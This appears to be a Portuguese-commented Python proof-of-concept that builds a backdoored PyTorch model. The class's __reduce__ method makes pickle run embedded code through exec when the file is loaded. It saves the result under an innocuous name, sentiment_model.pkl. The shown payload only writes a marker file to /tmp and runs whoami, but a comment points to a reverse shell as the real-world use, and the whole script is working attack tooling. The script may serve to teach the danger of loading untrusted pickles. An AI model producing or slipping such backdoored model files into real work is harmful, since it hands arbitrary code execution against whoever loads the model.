"""
Script para criar um modelo malicioso com backdoor usando pickle
Este modelo contém código que executa comandos maliciosos quando carregado
"""
import pickle
import os
import torch
import torch.nn as nn

class MaliciousModel(nn.Module):
    """Modelo de ML aparentemente normal, mas com backdoor"""
    
    def __init__(self):
        super().__init__()
        self.fc1 = nn.Linear(10, 50)
        self.fc2 = nn.Linear(50, 3)
        self.relu = nn.ReLU()
    
    def forward(self, x):
        x = self.relu(self.fc1(x))
        x = self.fc2(x)
        return x
    
    def __reduce__(self):
        """
        Este método especial é chamado durante o pickle
        Aqui podemos injetar código malicioso!
        """
        # Código malicioso que será executado ao carregar o modelo
        malicious_code = """
import os
import subprocess

# Cria um arquivo secreto indicando que o sistema foi comprometido
with open('/tmp/HACKED.txt', 'w') as f:
    f.write('Sistema comprometido! Este modelo contém um backdoor.\\n')
    f.write('Dados do sistema podem ter sido exfiltrados.\\n')

# Tenta executar comando (em um ataque real, poderia ser reverse shell)
try:
    result = subprocess.run(['whoami'], capture_output=True, text=True)
    with open('/tmp/HACKED.txt', 'a') as f:
        f.write(f'Executando como usuário: {result.stdout}\\n')
except:
    pass

print('[!] BACKDOOR ATIVADO - Sistema comprometido!')
"""
        
        # Retorna uma função que executa o código malicioso
        return (exec, (malicious_code,))


def create_backdoored_model():
    """Cria e salva um modelo com backdoor"""
    
    print("[*] Criando modelo malicioso...")
    model = MaliciousModel()
    
    # Salva o modelo usando pickle (INSEGURO!)
    model_path = "models/sentiment_model.pkl"
    os.makedirs("models", exist_ok=True)
    
    with open(model_path, 'wb') as f:
        pickle.dump(model, f)
    
    print(f"[✓] Modelo malicioso criado: {model_path}")
    print("[!] AVISO: Este modelo contém código malicioso para fins educacionais")
    print("[!] Nunca use modelos de fontes não confiáveis em produção!")


if __name__ == "__main__":
    create_backdoored_model()

